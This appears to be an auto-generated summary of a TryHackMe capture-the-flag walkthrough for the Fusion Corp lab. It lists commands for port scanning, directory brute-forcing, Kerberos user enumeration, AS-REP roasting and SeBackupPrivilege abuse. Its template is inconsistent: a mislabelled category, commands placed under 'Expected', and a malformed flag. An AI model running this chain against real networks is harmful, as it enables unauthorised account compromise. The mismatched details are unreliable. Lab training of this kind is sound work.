# Fusion Corp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9BDF200E1A6CA091`
> Repository: Slowdeb/Tryhackme
> Original path: Fusion Corp.md
> Source: https://github.com/Slowdeb/Tryhackme/blob/807db1d1d877ac045e0523a5e2aa5c4c3f273452/Fusion%20Corp.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `hash_cracking`
**Platform:** Unknown
**Difficulty:** hard

## Description

Public write-up for Fusion Corp.

## Concept

Reproduce the documented solution for Fusion Corp and recover the flag.

## Objective

Reproduce the documented solution for Fusion Corp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, gobuster, file, hashcat, john, impacket, evil-winrm

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sV -sC -p- fusioncorp.thm -oN nmap.txt

-sV    →  Probe open ports to determine service
-sC    →  Scan using the default set of scripts
-p-    →  Scan all ports
-oN   →  Save the ouput of the scan in a file
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
gobuster dir --wordlist /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt --url http://fusioncorp.thm -x .txt,.cgi,.php,.log,.bak,.xxx,.old

dir             → Uses directory/file enumeration mode
--wordlist  → Path to wordlist
--url           → specifies the path of the target url we want to find any hidden directories
-x              → Search for all files with the specified extentions
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
./kerbrute_linux_amd64 --dc ip_target -d fusion.corp userenum users.txt
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** GetNPUsers.py -no-pass -dc -ip ip_target_machine fusion.corp/lparker

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** rpcclient -U lparker ip_target_machine

queryuser jmurphy

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** Copy-FileSeBackupPrivilege .\flag.txt C:\Users\jmurphy\flag.txt -Overwrite

## Source

- Repository: `Slowdeb/Tryhackme`
- Path: `Fusion Corp.md`
- Commit: `807db1d1d877ac045e0523a5e2aa5c4c3f273452`
- URL: https://github.com/Slowdeb/Tryhackme/blob/807db1d1d877ac045e0523a5e2aa5c4c3f273452/Fusion%20Corp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
